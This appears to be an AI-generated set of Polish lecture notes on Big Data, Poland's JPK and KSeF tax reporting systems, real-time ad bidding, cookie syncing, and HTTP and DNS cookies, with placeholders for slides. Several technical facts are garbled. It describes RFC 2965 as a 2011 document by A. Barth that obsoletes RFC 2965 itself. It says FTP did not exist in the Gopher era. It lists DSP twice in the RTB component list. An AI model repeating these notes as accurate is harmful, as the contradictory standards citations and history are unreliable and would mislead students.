# Claude Sonnet 4.5 Thinking - Run 1

Token count: 37705
Word count: 13968
Character count: 103956

---

# NOTATKI Z WYKŁADU: BIG DATA, BEZPIECZEŃSTWO INFORMACJI I SOCJOTECHNIKA

## WPROWADZENIE DO BIG DATA I WYKORZYSTANIA DANYCH

Współczesny świat generuje ogromne ilości danych, które są nieustannie gromadzone, przetwarzane i wykorzystywane w różnych celach. Big Data to nie tylko sama wielkość zbiorów danych, ale przede wszystkim możliwości ich wykorzystania, które wcześniej były niedostępne. Wykład koncentruje się na praktycznych aspektach wykorzystania danych, zagrożeniach z tym związanych oraz na bezpieczeństwie informacji w erze cyfrowej.

### Optymalizacja serwisów internetowych

Jednym z podstawowych zastosowań gromadzenia danych jest optymalizacja serwisów internetowych. Firmy analizują zachowania użytkowników, aby zwiększyć szybkość ładowania stron, poprawić responsywność interfejsów i dostosować treści do oczekiwań odbiorców. Każde kliknięcie, czas spędzony na stronie, ruch kursora – wszystko to jest rejestrowane i analizowane.

Responsywność to kluczowy parametr współczesnych serwisów. Badania pokazują, że użytkownicy opuszczają strony, które ładują się dłużej niż 3 sekundy. Dlatego firmy inwestują ogromne środki w infrastrukturę serwerową, sieci dostarczania treści (CDN) i optymalizację kodu. Dane zbierane od użytkowników pozwalają precyzyjnie określić, które elementy strony spowalniają jej działanie i gdzie występują problemy z dostępem.

### Sprzężenie zwrotne z mediami społecznościowymi

Współczesny marketing wykorzystuje media społecznościowe nie tylko do promocji, ale przede wszystkim jako źródło danych o reakcjach konsumentów. Firmy monitorują wzmianki o swoich produktach, analizują sentymenty wypowiedzi i śledzą trendy.

**[WSTAW TUTAJ: 0__3_.pdf, page 1 - Support Network or Outward Hub and Spoke Twitter Community Structure]**

Bardzo interesującym zjawiskiem jest analiza struktur społeczności w mediach społecznościowych. Na pierwszym slajdzie widzimy wizualizację sieci użytkowników Twittera (obecnie X), którzy wymieniają się informacjami na temat produktów firmy Dell. Ten graf sieciowy został stworzony na podstawie 388 użytkowników Twittera, których tweety zawierały słowa "delllistens" lub "dellcares" w okresie od 12 do 19 lutego 2013 roku.

Struktura ta nazywana jest "Support Network" lub "Outward Hub and Spoke" (Sieć Wsparcia lub Model Piasty i Szprych). W centrum znajduje się główny hub – konto DellCares, które łączy się z wieloma innymi użytkownikami (szprychami). Istotną cechą tej struktury jest to, że użytkownicy nie łączą się między sobą bezpośrednio – każdy komunikuje się z centralnym hubem, ale nie ze sobą nawzajem. Otrzymują odpowiedzi od centrum obsługi klienta, ale nie tworzą własnych konwersacji między sobą.

Na diagramie widoczne są również:
- Małe, gęste grupy złożone z użytkowników wzajemnie połączonych, którzy współdziałają ze sobą oraz z hubem – prowadzą własne rozmowy na temat centrum wsparcia Dell
- Izolaty – użytkownicy, którzy nie nawiązali kontaktu z kontem wsparcia (lub jakimkolwiek innym kontem), mimo że użyli słów kluczowych w swoich tweetach

Zielone linie lub "krawędzie" reprezentują relacje "odpowiedzi" i "wzmianki" w tweecie. Niebieska krawędź pojawia się dla każdej relacji obserwowania (follow). Istnieje również pętla zwrotna dla każdego tweeta, który nie jest "odpowiedzią" ani "wzmianką".

**[WSTAW TUTAJ: 0__3_.pdf, page 2 - Broadcast Network Twitter Community Structure]**

Drugi typ struktury społeczności to "Broadcast Network" (Sieć Rozgłoszeniowa). W tym modelu hub jest otoczony przez wiele szprych, które retweetują materiał huba, ale nie łączą się między sobą. Reprezentują one audytorium dla nadawcy. Na diagramie widać sieć połączeń między 1 196 użytkownikami Twittera, którzy tweetowali na temat #killthetrade w okresie od 19 do 21 stycznia 2013 roku.

Charakterystyczne cechy tej struktury to:
- Izolaty wskazują, że wiadomość nadawcy ma zasięg wykraczający poza "stałych bywalców", którzy regularnie powtarzają komunikaty nadawcy
- Bardziej gęsto połączone grupy składają się z małych społeczności wzajemnie połączonych ludzi zainteresowanych dyskusją na temat huba sieci rozgłoszeniowej

Takie analizy struktur sieciowych pozwalają firmom zrozumieć, jak rozprzestrzeniają się informacje, kto jest influencerem, a kto tylko pasywnym odbiorcą. Dzięki temu można precyzyjnie targetować kampanie reklamowe i optymalizować komunikację z klientami.

### Testowanie produktów przed ich powstaniem

Jedną z fascynujących możliwości, jakie daje Big Data, jest testowanie koncepcji produktów jeszcze przed ich fizycznym wytworzeniem. Firma może stworzyć reklamę produktu, który w rzeczywistości nie istnieje lub którego produkcja nie jest jeszcze technologicznie możliwa. Następnie puszcza taką reklamę w internecie i obserwuje reakcje potencjalnych klientów.

Dzięki analizie feedbacku z różnych źródeł – komentarzy w mediach społecznościowych, wzmianek na forach, zapytań w wyszukiwarkach – firma może:
- Określić skalę potencjalnego popytu
- Ustalić optymalną cenę produktu dla różnych regionów geograficznych
- Zidentyfikować cechy produktu, które są najbardziej pożądane
- Wykryć potencjalne problemy lub zastrzeżenia klientów jeszcze przed rozpoczęciem produkcji

To rewolucyjne podejście minimalizuje ryzyko biznesowe. Zamiast inwestować miliony w produkcję, by później odkryć, że produkt nie cieszy się zainteresowaniem, firma może przeprowadzić tanie testy rynkowe na poziomie koncepcji.

### Nadzorowanie cyklu życia produktów z oprogramowaniem

Współczesne produkty, szczególnie elektronika konsumencka, zawierają coraz więcej oprogramowania. Smartfony, samochody, telewizory, lodówki – wszystkie te urządzenia są de facto komputerami ze specjalistycznym oprogramowaniem. I właśnie to oprogramowanie stanowi największe wyzwanie.

Wykładowca podkreślił kluczową kwestię: gdyby oprogramowanie miało być w 100% przetestowane, nigdy nie opuściłoby ono serwisu producenta. Testowanie wszystkich możliwych scenariuszy użytkowania, wszystkich kombinacji danych wejściowych, wszystkich interakcji z innymi programami – to jest praktycznie niemożliwe. Przestrzeń stanów do przetestowania rośnie wykładniczo wraz ze złożonością programu.

Dlatego producenci wypuszczają oprogramowanie przetestowane tylko na pewnym poziomie, z założeniem, że część błędów ujawni się dopiero podczas rzeczywistego użytkowania przez klientów. I tu pojawia się rola Big Data – monitorowanie produktów w terenie.

Niedokładności w oprogramowaniu oraz podatności związane z bezpieczeństwem ujawniają się w trakcie cyklu życia produktu. Producenci zbierają dane o:
- Awariach i zawieszeniach się oprogramowania (crash reports)
- Błędach krytycznych wpływających na funkcjonalność
- Degradacji jakości działania podzespołów w czasie
- Problemach z kompatybilnością z innym oprogramowaniem
- Podatnościach bezpieczeństwa wykrywanych przez badaczy lub eksploatowanych przez atakujących

Feedback, który producent otrzymuje zwrotnie od użytkowników (często automatycznie, poprzez telemetrię wbudowaną w produkt), daje możliwość wcześniejszego zareagowania. Szczególnie ważne jest to przy błędach krytycznych, które bezpośrednio odczuwa klient – mogą to być błędy związane z degradacją jakości podzespołów urządzenia lub błędy powodujące zawieszenie się całego urządzenia.

Współczesne systemy operacyjne (Windows, macOS, iOS, Android) automatycznie wysyłają raporty o awariach do producentów. Zawierają one szczegółowe informacje o stanie systemu w momencie awarii, co pozwala inżynierom odtworzyć problem i opracować poprawkę.

**[WSTAW TUTAJ: 0__3_.pdf, page 3 - DARPA - algorytm przeszukiwania zdjęć wg. cech]**

### Wyszukiwanie według obrazów

Rozwój sztucznej inteligencji i uczenia maszynowego umożliwił rewolucyjną funkcjonalność – wyszukiwanie według zawartości obrazów. Systemy takie jak Yandex czy Google Images pozwalają na wyszukiwanie na podstawie obiektu znajdującego się na zdjęciu.

Jak to działa? Algorytmy analizy obrazu wyodrębniają z fotografii charakterystyczne cechy – kształty, kolory, tekstury, wzorce. Następnie porównują te cechy z cechami wyodrębnionymi z milionów innych zdjęć zindeksowanych w sieci. Dzięki temu możliwe jest:
- Znalezienie innych zdjęć tego samego obiektu
- Identyfikacja produktu na podstawie jego zdjęcia
- Wyszukiwanie podobnych wizualnie obrazów
- Grupowanie zdjęć według zawartości

Na trzecim slajdzie widzimy zaawansowany projekt DARPA dotyczący algorytmów przeszukiwania zdjęć według cech wizualnych. DARPA (Defense Advanced Research Projects Agency) to agencja Departamentu Obrony USA odpowiedzialna za rozwój nowych technologii wojskowych. Fakt, że takie algorytmy są rozwijane przez agencje wojskowe, pokazuje ich strategiczne znaczenie.

Zastosowania są liczne:
- Handel elektroniczny – rozpoznawanie produktów na zdjęciach
- Bezpieczeństwo – identyfikacja obiektów i osób
- Medycyna – analiza zdjęć rentgenowskich i tomografii
- Archeologia – klasyfikacja artefaktów
- Rolnictwo – ocena jakości plonów

Dla zwykłych użytkowników najbardziej praktyczna funkcja to możliwość sfotografowania produktu i znalezienia informacji o nim lub miejsc, gdzie można go kupić.

## JEDNOLITY PLIK KONTROLNY I REWOLUCJA W SYSTEMIE PODATKOWYM

Jednym z najważniejszych tematów poruszonych na wykładzie była ewolucja systemu gromadzenia danych podatkowych w Polsce i związane z tym implikacje dla prywatności obywateli.

### Geneza JPK

Slajd, który wykładowca pokazał, pochodził z lat 2018-2019, ale tematy, które poruszał, są aktualne do dziś, a nawet nabrały jeszcze większego znaczenia. Chodziło o dane gromadzone z różnych obszarów działalności gospodarczej, które wymusiły zmiany w ordynacji podatkowej.

Początkowo system Jednolitego Pliku Kontrolnego (JPK) został wprowadzony jako narzędzie do walki z oszustwami podatkowymi i uszczelnienia systemu podatkowego. Przedsiębiorcy zobowiązani zostali do przesyłania do urzędów skarbowych szczegółowych danych o swojej działalności w ustandaryzowanym formacie elektronicznym.

**[WSTAW TUTAJ: 0__3_.pdf, page 4 - Jednolity Plik Kontrolny]**

Na slajdzie widzimy ilustrację kasy fiskalnej oraz listę różnych typów plików JPK, które przedsiębiorcy muszą przekazywać organom podatkowym. System JPK dzieli się na kilka rodzajów w zależności od rozmiaru przedsiębiorstwa i rodzaju danych:

**Jednolity Plik Kontrolny - podmioty zobowiązane do stosowania:**

1. mikroprzedsiębiorce
2. małego przedsiębiorce
3. średniego przedsiębiorce
4. dużego przedsiębiorce

Zgodnie z art. 193a. § 2 ordynacji podatkowej, wprowadzono następujące typy plików JPK:

- **JPK_KR** – z danymi z ksiąg rachunkowych
- **JPK_WB** – z danymi z wyciągów bankowych
- **JPK_MAG** – z danymi z magazynów
- **JPK_VAT** – z danymi z ewidencji zakupu i sprzedaży VAT
- **JPK_FA** – z danymi o fakturach VAT
- **JPK_PKPIR** – z danymi z podatkowej księgi przychodów i rozchodów
- **JPK_EWP** – z danymi z ewidencji przychodów
- **JPK_SF** – sprawozdania finansowe elektroniczne
- **JPK_VDEK** – będzie obowiązywać od 1 stycznia 2020 i ma zastąpić obecny plik JPK_VAT oraz deklarację VAT

Każdy z tych plików zawiera bardzo szczegółowe informacje o transakcjach, kontrahentach, stanach magazynowych czy przepływach pieniężnych. Pierwotnie pliki te były wysyłane raz na miesiąc (lub rzadziej, w zależności od rozmiaru firmy).

### Ograniczenia systemu JPK

Wykładowca zwrócił uwagę na kluczowe ograniczenie pierwotnego systemu JPK: **brak weryfikacji danych w czasie rzeczywistym**. Skoro dane były przesyłane raz na miesiąc, organy podatkowe mogły je przeanalizować dopiero po zakończeniu okresu rozliczeniowego. To dawało przedsiębiorcom teoretyczną możliwość dokonywania nieuczciwych transakcji, które byłyby wykrywane dopiero z miesięcznym opóźnieniem.

Dodatkowo, analiza samych plików JPK, choć bardzo szczegółowych, nie dawała pełnego obrazu przepływu towarów i usług w gospodarce. Poszczególne transakcje były widoczne tylko w kontekście pojedynczej firmy, bez możliwości automatycznego zestawienia ich z transakcjami kontrahentów.

### KSeF - Krajowy System e-Faktur

Z tych powodów Ministerstwo Finansów podjęło decyzję o stworzeniu znacznie bardziej zaawansowanego systemu – Krajowego Systemu e-Faktur (KSeF). System ten, którego wdrożenie rozpoczęło się od 1 stycznia 2022 roku (początkowo w formie dobrowolnej, a docelowo jako obowiązkowy), zmienia fundamentalnie sposób wystawiania i przesyłania faktur.

W systemie KSeF każda faktura jest wysyłana w czasie rzeczywistym do centralnego systemu Ministerstwa Finansów w momencie jej wystawienia. Ministerstwo:
- Ma natychmiastowy wgląd w każdą transakcję
- Może automatycznie zestawiać faktury sprzedaży jednej firmy z fakturami zakupu drugiej firmy
- Wykrywa rozbieżności i potencjalne oszustwa w czasie rzeczywistym
- Może szybko identyfikować tzw. "znikające podmioty" (firmy tworzone do wyłudzania VAT)
- Śledzi przepływ towarów i usług w całej gospodarce

**[WSTAW TUTAJ: 0__3_.pdf, page 5 - jutro może zaskoczyć?]**

### Wizja przyszłości - "jutro może zaskoczyć"

Wykładowca przedstawił prowokacyjną wizję tego, jak system gromadzenia danych o transakcjach może ewoluować w przyszłości. Na piątym slajdzie widzimy ilustrację koncepcji, którą zaproponował już 6 lat temu (czyli około 2018-2019 roku):

Wyobraźmy sobie sytuację:
- Klient A i Klient B kupują czekoladę
- Klient A płaci 6 złotych
- Klient B płaci 10 złotych
- Różnica wynosi 4 złote

Dlaczego Klient A dostaje czekoladę taniej? Według tej koncepcji, Klient A mógłby być "uprzywilejowany" w systemie, ponieważ zgodził się na udostępnienie swoich danych (profilu zakupowego, historii transakcji, danych demograficznych) w zamian za zniżkę.

Teraz następuje kluczowa część rozumowania: w styczniu, lutym, marcu i kwietniu klient widzi na swoim koncie PIT korekty dochodów. Ministerstwo Finansów mogłoby uznać, że **sprzedaż danych osobowych jest formą uzyskiwania przychodu**, który powinien być opodatkowany.

Logika byłaby następująca:
1. Klient dobrowolnie udostępnił swoje dane
2. W zamian otrzymał korzyść materialną (zniżkę 4 złote)
3. De facto "wykonał pracę" (dostarczył dane), za którą otrzymał wynagrodzenie
4. To wynagrodzenie podlega opodatkowaniu według odpowiedniej stawki

Wykładowca z satysfakcją zauważył, że po 6 latach jego przewidywanie co do ceny czekolady zaczyna się sprawdzać (rzeczywiście, inflacja spowodowała, że ceny tabliczek czekolady wzrosły do poziomu 6-10 złotych). Co do drugiej części prognozy – opodatkowania "sprzedaży danych" – jeszcze się nie sprawdziło, ale wykładowca ostrzega: "Pamiętajcie państwo, gdyby przypadkiem się ziściło, to ja proponowałem to pierwszy, 6 lat temu".

### E-paragon i walka o dane konsumentów

Wykładowca poruszył bardzo istotną kwestię wprowadzania systemu e-paragonów w Polsce. Okazuje się, że **dane o zakupach klientów są bezcenne** i o dostęp do nich toczy się prawdziwa batalia między różnymi podmiotami:

1. **Banki** – chcą znać nawyki zakupowe swoich klientów, aby oferować im dopasowane produkty finansowe (kredyty, karty kredytowe, ubezpieczenia)

2. **Sieci handlowe (markety)** – dla nich dane zakupowe to złoto; pozwalają optymalizować asortyment, układać produkty na półkach, personalizować promocje

3. **Firmy organizujące sprzedaż** – pośrednicy między producentami a sieciami handlowymi, którzy na podstawie danych mogą lepiej negocjować warunki

4. **Ministerstwo Finansów** – zainteresowane uszczelnieniem systemu podatkowego, ale też...

5. **...potencjalną sprzedażą hurtową tych danych do Big Techów amerykańskich** – i tu wykładowca zwraca uwagę na kontrowersyjny aspekt: państwo polskie, gromadząc gigantyczne ilości szczegółowych danych o zakupach wszystkich obywateli, mogłoby je sprzedać firmom takim jak Google, Amazon, Facebook/Meta. Dla tych firm dostęp do kompletnych danych o zakupach całego narodu byłby niezwykle cenny.

Wykładowca podejrzewa, że "dosyć duże pieniądze są w grze odnośnie tego, jakie preferencje i w jakiej bardzo dokładnej, ziarnistej części dokładności mogą być sprzedane". Ziarnistość danych oznacza poziom ich szczegółowości – czy są to ogólne kategorie zakupów, czy konkretne produkty z kodami kreskowymi, cenami, czasem zakupu, lokalizacją sklepu itp.

Co się ostatecznie stanie z tymi danymi? Wykładowca podsumowuje: "Jak to będzie – zobaczymy. Klient pewnie, jak to klient, w 99% nie będzie świadomy." I dodaje przestrogę dla przyszłych informatyków: "Państwo jako przyszła kadra techniczna powinniście przynajmniej trzymać rękę na pulsie odnośnie tego, jak ewoluuje technologia."

### Ewolucja internetu i serwisów WWW

Wykładowca podzielił się osobistymi wspomnieniami z początków internetu, co pozwala zrozumieć, jak radykalnie zmieniło się podejście do danych i prywatności.

**Wczesne lata internetu (lata 90. XX wieku):**
- Pierwotnie internet był tekstowy
- Programy takie jak Gopher dawały możliwość ściągania plików
- Nie było jeszcze popularnej usługi FTP w dzisiejszej formie
- Komunikacja była prosta, bezpośrednia, bez zaawansowanego śledzenia użytkowników

**Pojawienie się WWW (World Wide Web):**
Po 4-5 latach funkcjonowania internetu pojawiło się WWW z przeglądarkami graficznymi. To spowodowało "ożywienie" – nagle internet stał się dostępny dla zwykłych użytkowników, nie tylko dla naukowców i technicznych entuzjastów.

Strony internetowe zaczęły "pączkować w zakresie nowych funkcjonalności". To znaczy, że początkowo proste strony HTML zyskiwały coraz to nowe możliwości:
- Formularze interaktywne
- JavaScript do dynamicznych efektów
- Bazy danych w tle
- Systemy logowania użytkowników
- Koszyki zakupowe
- Systemy płatności

**Specjalizacja serwisów:**
Funkcjonalności rozwinęły się tak intensywnie, że zaczęły tworzyć własne, wyspecjalizowane byty. Wykładowca podaje przykład: "W tej chwili mamy całe platformy sprzedażowe, które są osobnymi firmami, zajmującymi się specjalistycznie tym, co kiedyś było dodatkiem do zwykłej strony."

Firmy takie jak Shopify, WooCommerce, Magento powstały wyłącznie po to, by obsługiwać sprzedaż online. To, co kiedyś było prostą funkcją "zamów przez email", przekształciło się w skomplikowane ekosystemy z zarządzaniem magazynem, integracją z płatnościami, systemami CRM, narzędziami analitycznymi itp.

## REAL-TIME BIDDING - JAK STALIŚMY SIĘ TOWAREM

### Mechanizm aukcji reklamowej

Wykładowca przedstawił fascynujący i jednocześnie niepokojący obraz tego, jak funkcjonuje współczesna reklama internetowa. Kluczowe stwierdzenie brzmi: **"Każdy klient, każdy z nas wchodząc na stronę, jest towarem."**

**[WSTAW TUTAJ: 0__3_.pdf, page 8 - Ustalanie profilu poszukiwanego klienta (tzw. look-alike)]**

Proces Real-Time Bidding (licytacja w czasie rzeczywistym) działa w następujący sposób:

1. **Użytkownik wchodzi na stronę internetową** – przeglądarka wysyła żądanie załadowania strony

2. **Strona zawiera miejsca na reklamy** – tzw. ad slots, puste miejsca przeznaczone na wyświetlanie reklam

3. **W około 200 milisekundach trwa aukcja profilu użytkownika** – to niezwykle krótki czas (1/5 sekundy), ale dla komputerów to wystarczająco dużo, by przeprowadzić złożony proces

4. **Reklamodawca z jednej strony, broker danych z drugiej** – reklamodawca (firma chcąca wyświetlić reklamę) określa profil idealnego klienta; broker danych (firma gromadząca i sprzedająca informacje o użytkownikach internetu) ma profile rzeczywistych użytkowników

5. **Dopasowanie i licytacja** – system automatycznie sprawdza, jak dobrze profil konkretnego użytkownika pasuje do oczekiwań reklamodawcy

6. **Reklamodawca określa, ile jest gotów zapłacić** – im lepsze dopasowanie, tym wyższa stawka

7. **Jeśli kilku reklamodawców jest zainteresowanych** – odbywa się aukcja, wygrywa ten, kto zaoferuje najwięcej

8. **Wyświetlenie reklamy** – zwycięzca aukcji ma swoją reklamę wyświetloną użytkownikowi

**[WSTAW TUTAJ: 0__3_.pdf, page 9 - diagram procesu RTB z różnymi platformami]**

Na slajdzie 9 widzimy szczegółowy diagram architektury systemu Real-Time Bidding. Pokazuje on różne komponenty zaangażowane w proces:

**Główni gracze:**

1. **REKLAMODAWCA** – firma chcąca wyświetlić reklamę

2. **AGENCJA MEDIOWA** – pośrednik między reklamodawcą a platformami reklamowymi; pomaga w tworzeniu kampanii i optymalizacji

3. **DSP (Demand Side Platform - Platforma Popytowa)** – system, który w imieniu reklamodawcy uczestniczy w aukcjach i kupuje miejsca reklamowe; optymalizuje wydatki, aby osiągnąć cele kampanii (np. określoną liczbę wyświetleń w określonej grupie docelowej)

4. **PRZEGLĄDARKA** (użytkownik) – osoba odwiedzająca stronę internetową

5. **STRONA INTERNETOWA (WYDAWCA)** – właściciel strony, który udostępnia miejsca na reklamy

6. **SERWER REKLAM WYDAWCY** – serwer po stronie właściciela strony, który zarządza miejscami reklamowymi

7. **PLATFORMA POPYTOWA (DSP)** – na diagramie widzimy, że jest to element łączący stronę internetową z giełdą reklam

8. **GIEŁDA REKLAM** – miejsce, gdzie odbywa się aukcja; pośredniczy między stroną internetową a reklamodawcami

9. **BROKER DANYCH** – gromadzi i udostępnia informacje o użytkownikach; wzbogaca profil użytkownika o dodatkowe dane

10. **BAZA OBECNYCH KLIENTÓW (CRM)** – dane reklamodawcy o jego własnych klientach; używane do tworzenia profili "look-alike" (podobnych użytkowników)

11. **PLATFORMA ZARZĄDZANIA DANYMI (DMP - Data Management Platform)** – centralne repozytorium danych o użytkownikach; integruje dane z różnych źródeł; tworzy segmenty użytkowników

**Przepływ procesu (według diagramu):**

- Użytkownik wchodzi na stronę
- Przeglądarka komunikuje się z serwerem strony
- Strona zawiera kod do serwerów reklamowych
- Serwer reklamowy inicjuje aukcję na giełdzie reklam
- Giełda reklam komunikuje się z różnymi DSP
- DSP konsultują się z DMP i brokerem danych, aby ocenić wartość użytkownika
- DSP składają oferty (biometrics – tutaj oznacza dane biometryczne/charakterystyczne użytkownika)
- Giełda wybiera zwycięzcę
- Reklama zwycięzcy jest wyświetlana użytkownikowi
- Jednocześnie następuje synchronizacja cookies między różnymi systemami

### Dane zbierane podczas aukcji

**[WSTAW TUTAJ: 0__3_.pdf, page 10 - Licytacja na giełdzie reklam (Real-Time Bidding)]**

Wykładowca szczegółowo omówił, jakie dane są przesyłane podczas procesu licytacji. Na slajdzie 10 widzimy schemat pokazujący przepływ danych między:
- **SSP** (Supply Side Platform - Platforma Podażowa) – reprezentuje wydawców (właścicieli stron)
- **GIEŁDA** – miejsce aukcji
- **DSP** (Demand Side Platform) – reprezentuje reklamodawców
- **DMP** (Data Management Platform) – baza danych użytkowników

Zapytanie wysyłane na giełdę reklam zawiera:
- **Identyfikator użytkownika** – unikalny ciąg znaków przypisany do konkretnego użytkownika (często w formie cookie)
- **Płeć** – jeśli została określona
- **Rok urodzenia** – pozwala określić wiek i grupę demograficzną
- **Numer IP** – adres komputera w sieci; pozwala określić lokalizację geograficzną i dostawcę internetu
- **Lokalizację** – czasem precyzyjną (jeśli użytkownik wyraził zgodę na udostępnienie lokalizacji GPS), czasem przybliżoną (na podstawie IP)
- **Zainteresowania** – kategorie tematów, którymi użytkownik się interesuje (wynikające z historii przeglądania)
- **Link, który może ujawniać, z jakiej strony przychodzi użytkownik** – tzw. referer; pokazuje, skąd użytkownik dotarł na obecną stronę
- **Treść wyszukiwania, która doprowadziła na tę stronę** – słowa kluczowe wpisane w wyszukiwarkę
- **Nadaną stronę kategorią** – tematyka strony, na której znajduje się miejsce reklamowe

Wykładowca podkreślił kluczowy aspekt: "Niektórzy podają prawdziwe dane, wtedy brokerzy dostają większą zawartość, ponieważ te bazy ze sobą rozmawiają. Wystarczy raz się 'wysypać', a komplet danych zostanie dosłany do reklamodawcy."

Co to oznacza w praktyce? Jeśli użytkownik na jednej stronie podał prawdziwe dane (np. przy zakładaniu konta w sklepie internetowym), a na innej stronie ma ten sam identyfikator w cookie, to systemy brokerów danych potrafią połączyć te informacje. W rezultacie, nawet jeśli na większości stron użytkownik pozostaje anonimowy, jego prawdziwe dane (imię, nazwisko, adres email, numer telefonu) mogą zostać powiązane z jego profilem zachowań.

### Ceny w systemie RTB

Wykładowca pokazał konkretne kwoty, jakie płacą reklamodawcy: **$0.005** (5 tysięcznych dolara) za pojedyncze wyświetlenie reklamy dobrze dopasowanemu użytkownikowi.

To może się wydawać niewielką kwotą, ale:
- Pojedynczy użytkownik może zobaczyć dziesiątki reklam dziennie
- Popularna strona internetowa ma miliony odsłon dziennie
- Łączne kwoty stają się bardzo znaczące

Przykładowe wyliczenie:
- Strona z 10 milionami odsłon dziennie
- 3 miejsca reklamowe na każdej stronie
- 30 milionów wyświetleń reklam dziennie
- 30,000,000 × $0.005 = $150,000 dziennie
- Około $4,5 miliona miesięcznie tylko z reklam

Dla serwisów to znaczące kwoty, które uzasadniają inwestycje w systemy reklamowe.

### Synchronizacja ciasteczek (Cookie Syncing)

**[WSTAW TUTAJ: 0__3_.pdf, page 12 - Synchronizowanie ciasteczek (Cookie Syncing / Matching)]**

Po każdej transakcji (wyświetleniu reklamy) następuje **synchronizacja danych w zakresie brokera danych i ciasteczek**, które są gromadzone. Na slajdzie 12 widzimy, jak przebiega ten proces.

Po zakończonej licytacji identyfikator użytkownika, który był wystawiony na giełdzie reklam, trafia do zwycięzcy. Dzięki temu platforma DSP (działająca na zlecenie reklamodawcy) będzie mogła go rozpoznać w kolejnych licytacjach. To pozwala uniknąć wielokrotnego pokazywania tej samej reklamy użytkownikowi, który już na nią zareagował (lub świadomie ją zignorował).

Proces synchronizacji:
1. SSP ma swój identyfikator użytkownika (ID=123)
2. Po aukcji wysyła żądanie cookie sync do przeglądarki użytkownika
3. Przeglądarka następnie komunikuje się z DSP
4. DSP przypisuje własny identyfikator do tego samego użytkownika (ID=123 w swoim systemie)
5. Teraz SSP i DSP mogą rozpoznać tego samego użytkownika, mimo że każdy używa własnego systemu identyfikacji
6. DMP (Data Management Platform) również uczestniczy w synchronizacji

Wykładowca ostrzega: "Ten update jest ciągły. Stąd naprawdę warto zadbać o to, żeby po zamknięciu kart odpowiednio wyczyścić, bo te ciasteczka po prostu między sobą mogą zacząć, czy też podmioty, które operują na danych stronach, zacząć wymieniać dane między sobą."

Zalecenia dla użytkowników:
- Regularnie czyścić cookies w przeglądarce
- Nie mieć otwartych zbyt wielu kart jednocześnie
- Używać trybu prywatnego/incognito dla wrażliwych działań
- Rozważyć stosowanie blokerów śledzenia

### Ciasteczka HTTP - szczegóły techniczne

**[WSTAW TUTAJ: 0__3_.pdf, page 13 - HTTP Cookie - standaryzacja]**

Dla osób zainteresowanych technicznymi szczegółami, wykładowca wskazał na dokument RFC 2965, który opisuje używanie ciasteczek w usługach HTTP. Na slajdzie 13 widzimy fragment tego dokumentu.

RFC (Request for Comments) to seria numerowanych dokumentów opisujących standardy internetowe. RFC 2965 to konkretnie dokument z kwietnia 2011 roku autorstwa A. Barth z UC Berkeley, zatytułowany "HTTP State Management Mechanism" (Mechanizm Zarządzania Stanem HTTP).

Z abstraktu dokumentu dowiadujemy się:
- Dokument definiuje pola nagłówków HTTP Cookie i Set-Cookie
- Te pola mogą być używane przez serwery HTTP do przechowywania stanu (tzw. cookies) u agentów użytkownika HTTP
- Pozwala to serwerom utrzymywać sesję stanową (stateful session) poprzez w większości bezstanowy protokół HTTP
- Mimo że cookies mają wiele historycznych niedociągłości, które obniżają ich bezpieczeństwo i prywatność, pola Cookie i Set-Cookie są szeroko używane w internecie
- Ten dokument dezaktualizuje RFC 2965

Dokument ma rozbudowaną strukturę z sekcjami dotyczącymi:
- Konformance Criteria (Kryteria Zgodności)
- Syntax Notation (Notacja Składniowa)
- Terminology (Terminologia)
- Server Requirements (Wymagania dla Serwera) - jak serwery powinny ustawiać cookies
- User Agent Requirements (Wymagania dla Agenta Użytkownika) - jak przeglądarki powinny obsługiwać cookies
- Cookie Header (Nagłówek Cookie)
- Security Considerations (Zagadnienia Bezpieczeństwa) - m.in. Clear Text, Session Identifiers, Weak Confidentiality, Weak Integrity, Reliance on DNS
- IANA Considerations (Zagadnienia IANA)
- References (Referencje)
- Acknowledgements (Podziękowania)

Wykładowca sugeruje, że analiza standardów cookies mogłaby być "fajnym tematem pracy dyplomowej związanym z tym, ale to już nie w obrębie wykładu". Rzeczywiście, głęboka analiza mechanizmów cookies, ich ewolucji, podatności bezpieczeństwa i wpływu na prywatność mogłaby stanowić solidną pracę badawczą.

### Ciasteczka DNS - rzadziej znane zagrożenie

**[WSTAW TUTAJ: 0__3_.pdf, page 14 - DNS Cookies]**

Wykładowca zwrócił uwagę na mniej znany fakt: **ciasteczka są osadzane nie tylko przez protokół HTTP, ale również przez DNS** (Domain Name System). Na slajdzie 14 widzimy dokument RFC 7873 z maja 2016 roku, autorstwa D. Eastlake 3rd (Huawei) i M. Andrews (ISC), zatytułowany "Domain Name System (DNS) Cookies".

DNS to system tłumaczący nazwy domenowe (np. www.example.com) na adresy IP (np. 192.0.2.1). Każdy raz, gdy wpisujemy nazwę strony w przeglądarce, komputer musi zapytać serwer DNS o odpowiadający jej adres IP.

Z abstraktu RFC 7873:
- DNS Cookies to lekki mechanizm bezpieczeństwa transakcji DNS
- Zapewnia ograniczoną ochronę serwerów i klientów DNS przed coraz powszechniejszymi atakami typu denial-of-service i amplification/forgery (odmowa usługi i amplifikacja/fałszerstwo)
- Lub atakami cache poisoning (zatrucie pamięci podręcznej) wykonywanymi przez atakujących znajdujących się poza ścieżką transmisji
- DNS Cookies są tolerowane przez NAT, NAT-PT (Network Address Translation - Translacja Adresów Sieciowych)
- I protokoły anycast, które można stopniowo wdrażać

**Status dokumentu:** To jest dokument Internet Standards Track (ścieżka standardów internetowych), produkt Internet Engineering Task Force (IETF), reprezentujący konsensus społeczności IETF.

**Kluczowe zastrzeżenie:** "Ponieważ DNS Cookies są zwracane tylko na adres IP, z którego zostały pierwotnie otrzymane, nie mogą być używane do ogólnego śledzenia użytkowników internetu."

Mimo tego zastrzeżenia, wykładowca pokazał praktyczny przykład przechwycenia DNS cookie za pomocą Wiresharka (programu do analizy ruchu sieciowego).

**[WSTAW TUTAJ: 0__3_.pdf, page 15 - Przechwycone DNS Cookie w Wireshark]**

Na slajdzie 15 widzimy zrzut ekranu z Wiresharka pokazujący rzeczywisty pakiet DNS zawierający ciasteczko. W szczegółach pakietu widoczna jest długa sekwencja alfanumeryczna/binarna, która zawiera to ciasteczko. Wykładowca pokazuje część, gdzie DNS przesyła ciasteczko – jest to długi ciąg znaków w formacie szesnastkowym.

Co to oznacza w praktyce? Mimo że teoretycznie DNS cookies nie służą do śledzenia użytkowników, w praktyce mogą być wykorzystywane do:
- Identyfikacji użytkownika na podstawie adresu IP
- Korelacji zapytań DNS z konkretnymi użytkownikami
- Budowania profili przeglądania (jakie domeny odwiedza dany użytkownik)

